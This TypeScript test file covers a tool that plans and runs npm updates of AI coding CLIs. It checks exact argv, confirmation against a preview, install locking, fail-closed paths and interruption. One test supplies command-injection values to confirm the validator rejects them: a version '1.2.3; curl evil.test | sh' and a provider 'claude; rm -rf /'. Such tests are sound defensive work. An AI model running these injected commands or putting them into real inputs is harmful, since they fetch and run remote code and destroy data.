import * as NodeServices from '@effect/platform-node/NodeServices'
import { assert, describe, it } from '@effect/vitest'
import { type KernelShape } from '@notrecode/kernel/kernel-service'
import { type OperationDef, type UnaryKind } from '@notrecode/kernel/operation'
import { Effect, Exit, Fiber, FileSystem, Path } from 'effect'
import { harnessVersions } from '../src/version-contract.ts'
import { harnessUpdate, harnessUpdateNow, harnessUpdatePlan } from '../src/version-update-contract.ts'
import { accountsKernel, withEnv } from './harness.ts'
import { packages, workspace } from './update-workspace.ts'

const invoke = <I, O, E>(kernel: KernelShape, operation: OperationDef<I, O, E, UnaryKind>, input: I, env: Record<string, string>) =>
  kernel.invoke(operation, input).pipe(withEnv(env))

describe('harness update', () => {
  it.live(
    'plans only for the installs it can drive, and describes a manual one',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace({ manual: ['opencode'] })
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { targetVersion: '2.1.400' }, work.env)
          const claude = plan.targets.find(each => each.provider === 'claude')
          assert.include(claude, { state: 'ready', manager: 'npm', targetVersion: '2.1.400', lockKey: work.prefix, installOwner: 'npm' })
          // The exact argv, one element per word: no shell sees the package or the version.
          assert.deepEqual(claude?.argv, [work.manager, 'install', '--global', '--ignore-scripts', '@anthropic-ai/claude-code@2.1.400'])
          const manual = plan.targets.find(each => each.provider === 'opencode')
          assert.include(manual, { state: 'manual' })
          assert.deepEqual(manual?.argv, [])
          assert.include(manual?.hint, 'the way it was installed')
          assert.include(
            plan.targets.find(each => each.provider === 'codex'),
            { state: 'missing' },
          )
          assert.include(plan.summary, { ready: 1, manual: 1 })
          // Previewing never installs.
          assert.deepEqual(yield* work.installerLog(), [])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'runs the installer once and proves the new version by re-reading the executable',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          const report = yield* invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env)
          const [outcome] = report.outcomes
          assert.include(outcome, { state: 'updated', verifiedVersion: '2.1.400', targetVersion: '2.1.400', fromVersion: '2.1.314', exitCode: 0 })
          assert.strictEqual(yield* work.version('claude'), '2.1.400 (Claude Code)')
          // Exactly one run, with the argv the plan printed: the version is one word, never a command.
          assert.deepEqual(yield* work.installerLog(), ['install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400'])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'refuses a plan whose install changed since the preview, before any side effect',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          // Somebody upgraded the CLI by hand between the preview and the approval.
          yield* work.setVersion('claude', '2.1.500')
          const answer = yield* Effect.exit(invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env))
          assert.isTrue(Exit.isFailure(answer))
          assert.include(Exit.isFailure(answer) ? JSON.stringify(answer.cause) : '', 'changed since the preview')
          assert.deepEqual(yield* work.installerLog(), [])
          assert.strictEqual(yield* work.version('claude'), '2.1.500 (Claude Code)')
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'serializes two updates of one install, so the second sees the first one done',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace({ delayMs: 300 })
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          const run = { planId: plan.planId, confirm: true as const }
          const [first, second] = yield* Effect.all([invoke(kernel, harnessUpdate, run, work.env), invoke(kernel, harnessUpdate, run, work.env)], {
            concurrency: 2,
          })
          assert.deepEqual([first.outcomes[0]?.state, second.outcomes[0]?.state].sort(), ['already-current', 'updated'])
          // The fixture installer fails when two runs overlap: one line is the proof the install lock held.
          assert.deepEqual(yield* work.installerLog(), ['install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400'])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'an installer that exits 0 without changing the version is a failure',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace({ frozen: true })
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          const report = yield* invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env)
          const [outcome] = report.outcomes
          assert.include(outcome, { state: 'failed', exitCode: 0, verifiedVersion: '2.1.314' })
          assert.include(outcome?.message ?? '', 'exited 0')
          assert.strictEqual(yield* work.version('claude'), '2.1.314 (Claude Code)')
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'an unwritable install fails closed without running the installer',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const fs = yield* FileSystem.FileSystem
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          yield* fs.chmod(work.prefix, 0o555)
          const report = yield* invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env)
          const [outcome] = report.outcomes
          assert.include(outcome, { state: 'failed' })
          assert.include(outcome?.message ?? '', 'not writable')
          assert.include(outcome?.hint ?? '', 'install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400')
          assert.deepEqual(yield* work.installerLog(), [])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'a version that is not a version, and a provider nobody has, are refused at the boundary',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const badVersion = yield* Effect.exit(kernel.invokeEncoded('harness.updatePlan', { targetVersion: '1.2.3; curl evil.test | sh' }))
          assert.isTrue(Exit.isFailure(badVersion))
          // The provider field is a closed set: a shell fragment is not a provider at any surface.
          const badProvider = yield* Effect.exit(kernel.invokeEncoded('harness.updatePlan', { providers: ['claude; rm -rf /'] }))
          assert.isTrue(Exit.isFailure(badProvider))
          assert.deepEqual(yield* work.installerLog(), [])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'an interrupted update never starts the next CLI',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace({ install: ['claude', 'codex'], delayMs: 400 })
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const, 'codex' as const], targetVersion: '2.1.400' }, work.env)
          const fiber = yield* Effect.forkChild(invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env))
          yield* work.waitFor(work.installerLog().pipe(Effect.map(lines => lines.length >= 1)))
          yield* Fiber.interrupt(fiber)
          // The second CLI was never handed to the installer.
          assert.deepEqual(yield* work.installerLog(), ['install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400'])
          assert.strictEqual(yield* work.version('codex'), 'codex-cli 0.159.2')
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'plans and runs in one call, for a surface that already took the confirmation',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          // No planId to hand on: the call makes the plan, then runs the row it marked ready.
          const report = yield* invoke(kernel, harnessUpdateNow, { providers: ['claude' as const], targetVersion: '2.1.400', confirm: true as const }, work.env)
          assert.include(report.outcomes[0], { state: 'updated', verifiedVersion: '2.1.400', targetVersion: '2.1.400' })
          assert.strictEqual(yield* work.version('claude'), '2.1.400 (Claude Code)')
          assert.deepEqual(yield* work.installerLog(), ['install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400'])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'a CLI this installation is reading right now is reported busy, not replaced',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const path = yield* Path.Path
          const fs = yield* FileSystem.FileSystem
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ onlyNamedCli: true })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          // From here on the fixture CLI writes a signal and waits, so its version read is still in flight.
          const trigger = path.join(work.root, 'release')
          const signal = path.join(work.root, 'reading')
          const versionFile = path.join(work.prefix, 'lib', 'node_modules', packages.claude.pkg, 'version')
          yield* fs.writeFileString(
            path.join(work.prefix, 'lib', 'node_modules', packages.claude.pkg, 'bin', 'claude'),
            `#!/bin/sh\nprintf x > '${signal}'\nwhile [ ! -f '${trigger}' ] && [ -d '${path.dirname(trigger)}' ]; do /bin/sleep 0.02; done\nIFS= read -r version < '${versionFile}'\nprintf '%s\\n' "$version"\n`,
          )
          const reading = yield* Effect.forkChild(invoke(kernel, harnessVersions, {}, work.env))
          yield* work.waitFor(fs.exists(signal))
          const report = yield* invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env)
          assert.include(report.outcomes[0], { state: 'busy' })
          assert.deepEqual(yield* work.installerLog(), [])
          yield* fs.writeFileString(trigger, '')
          yield* Fiber.join(reading)
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )
})
